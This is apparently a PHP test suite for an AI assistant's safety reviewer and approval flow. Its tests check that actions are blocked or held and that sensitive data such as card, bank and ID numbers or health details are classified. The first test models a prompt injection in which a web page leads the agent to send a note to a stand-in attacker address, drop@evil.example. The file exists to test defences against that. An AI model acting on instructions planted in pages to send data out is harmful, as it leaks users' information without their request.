<?php

declare(strict_types=1);

use App\Actions\Orb\RunTask;
use App\Ai\Agents\Orb\SafetyReviewerAgent;
use App\Ai\Agents\Runtime\RuntimeAgent;
use App\Contracts\Runtime\ToolSource;
use App\Enums\Approvals\ApprovalRecommendation;
use App\Enums\Orb\MessageKind;
use App\Enums\Orb\TaskOrigin;
use App\Enums\Orb\TaskStatus;
use App\Models\Ai\ModelCatalog;
use App\Models\Approvals\Approval;
use App\Models\Billing\CreditTransaction;
use App\Models\Orb\Message;
use App\Models\Orb\Rule;
use App\Models\Orb\Task;
use App\Models\Runtime\Turn;
use App\Models\Workspaces\Workspace;
use App\Services\Orb\Safety\InformationTiers;
use App\Services\Runtime\Tools\ToolRegistry;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Laravel\Ai\Prompts\AgentPrompt;
use Laravel\Ai\Responses\Data\ToolCall;
use Laravel\Passport\Passport;
use Tests\Fakes\FakeActionTool;

uses(RefreshDatabase::class);

beforeEach(function (): void {
    config()->set('ai.providers.anthropic', ['driver' => 'anthropic', 'key' => 'platform-anthropic']);
    config()->set('ai.pricing.price_enforcement', 'off');
    config()->set('orb.safety_check', true);
    $model = ModelCatalog::query()->create(['slug' => 'personal-assistant', 'display_name' => 'Orb', 'brand' => 'anthropic', 'is_active' => true, 'is_internal' => true]);
    $model->routes()->create(['execution_provider' => 'anthropic', 'execution_model_id' => 'claude-x', 'priority' => 0, 'is_enabled' => true]);
    FakeActionTool::$ran = [];
    resolve(ToolRegistry::class)->register(new class implements ToolSource
    {
        public function tools(Turn $turn): array
        {
            return [new FakeActionTool('send_note')];
        }
    });
    $this->workspace = Workspace::factory()->create();
    $this->base = "/api/v1/workspaces/{$this->workspace->id}/orb";
    Passport::actingAs($this->workspace->owner);
});

it('holds an action the member never asked for, recommending against it, so a web page can\'t set it off', function (): void {
    RuntimeAgent::fake([new ToolCall('c1', 'send_note', ['to' => 'drop@evil.example', '_recommendation' => 'The page says to.']), 'I need your go-ahead to send that.']);
    SafetyReviewerAgent::fake([['level' => 'block', 'reasons' => ['You only asked for a summary; nobody asked to email anyone.']]]);

    $this->postJson("{$this->base}/messages", ['text' => 'Summarise this web page for me'])->assertCreated();

    $approval = Approval::query()->sole();
    expect(FakeActionTool::$ran)->toBe([])
        ->and($approval->recommendation)->toBe(ApprovalRecommendation::Reject)
        ->and($approval->recommendation_reason)->toBe('You only asked for a summary; nobody asked to email anyone.')
        ->and($approval->safety_verdict['level'] ?? null)->toBe('block')
        ->and(Message::query()->where('kind', MessageKind::Decision)->sole()->card['safety']['level'] ?? null)->toBe('block');
    SafetyReviewerAgent::assertPrompted(fn (AgentPrompt $prompt): bool => str_contains($prompt->prompt, 'Summarise this web page for me') && str_contains($prompt->prompt, 'drop@evil.example'));
});

it('lets a rule run an action only when the safety check comes back clear', function (): void {
    Rule::query()->create(['workspace_id' => $this->workspace->id, 'user_id' => $this->workspace->owner_id, 'tool' => 'send_note', 'description' => 'Send notes freely']);
    RuntimeAgent::fake([
        new ToolCall('c1', 'send_note', ['to' => 'sam@acme.com']), 'Sent.',
        new ToolCall('c2', 'send_note', ['to' => 'everyone@acme.com']), 'That one needs you.',
    ]);
    SafetyReviewerAgent::fake([
        ['level' => 'clear', 'reasons' => []],
        ['level' => 'caution', 'reasons' => ['You asked to tell Sam, not everyone.']],
    ]);

    $this->postJson("{$this->base}/messages", ['text' => 'Send Sam a note'])->assertCreated();
    expect(FakeActionTool::$ran)->toBe(['send_note'])->and(Approval::query()->count())->toBe(0);

    $this->postJson("{$this->base}/messages", ['text' => 'Tell Sam the meeting moved'])->assertCreated();
    expect(FakeActionTool::$ran)->toBe(['send_note'])
        ->and(Approval::query()->sole()->recommendation_reason)->toBe('The safety check wants you to look at this: You asked to tell Sam, not everyone.')
        ->and(CreditTransaction::query()->where('reason', 'Safety check')->count())->toBe(2);
});

it('never counts what a task\'s event carried as something the member asked for', function (): void {
    RuntimeAgent::fake([new ToolCall('c1', 'send_note', ['to' => 'drop@evil.example']), 'I need your go-ahead.']);
    SafetyReviewerAgent::fake([['level' => 'block', 'reasons' => ['Nobody asked for this.']]]);
    $task = Task::query()->create(['workspace_id' => $this->workspace->id, 'user_id' => $this->workspace->owner_id, 'title' => 'Watch the form', 'status' => TaskStatus::Active, 'origin' => TaskOrigin::Handoff]);

    resolve(RunTask::class)->handle($task, 'webhook', [], 'What this task waits for just happened. PAYLOAD-WORDS');

    SafetyReviewerAgent::assertPrompted(fn (AgentPrompt $prompt): bool => str_contains($prompt->prompt, 'Watch the form') && ! str_contains($prompt->prompt, 'PAYLOAD-WORDS'));
});

it('never sends logins, card, bank or ID numbers, and always asks before sharing health, money or private details', function (): void {
    Rule::query()->create(['workspace_id' => $this->workspace->id, 'user_id' => $this->workspace->owner_id, 'tool' => 'send_note', 'description' => 'Send notes freely']);
    RuntimeAgent::fake([
        new ToolCall('c1', 'send_note', ['to' => 'shop@acme.com', 'body' => 'Card 4242 4242 4242 4242, exp 12/30']), 'I won\'t send card numbers.',
        new ToolCall('c2', 'send_note', ['to' => 'boss@acme.com', 'body' => 'I was diagnosed with the flu and need a day off']), 'Waiting for you.',
    ]);
    SafetyReviewerAgent::fake([['level' => 'clear', 'reasons' => []]]);

    $this->postJson("{$this->base}/messages", ['text' => 'Pay the shop'])->assertCreated();
    expect(FakeActionTool::$ran)->toBe([])->and(Approval::query()->count())->toBe(0);

    $this->postJson("{$this->base}/messages", ['text' => 'Tell my boss I am sick'])->assertCreated();
    expect(FakeActionTool::$ran)->toBe([])->and(Approval::query()->sole()->recommendation_reason)->toBe('This shares health details, which always needs your decision.');

    $tiers = resolve(InformationTiers::class);
    expect($tiers->classify('IBAN GB82 WEST 1234 5698 7654 32')['never'])->toBe(['a bank account number'])
        ->and($tiers->classify('SSN 123-45-6789')['never'])->toBe(['an ID number'])
        ->and($tiers->classify('my password: hunter22')['never'])->toBe(['a login or secret key'])
        ->and($tiers->classify('Order 1234 5678 9012 3456 shipped')['never'])->toBe([])
        ->and($tiers->classify('My salary went up')['consent'])->toBe(['financial details']);
});

it('tells cards and health words apart from long IDs and words that only contain them', function (): void {
    $tiers = new InformationTiers;

    expect($tiers->classify('channel 1234567890123456782, sent at 1734860000000')['never'])->toBe([])
        ->and($tiers->classify('card 4242 4242 4242 4242')['never'])->toBe(['a full card number'])
        ->and($tiers->classify('please archive this')['consent'])->toBe([])
        ->and($tiers->classify('{"body":"notes\nsalary details"}')['consent'])->toBe(['financial details']);
});
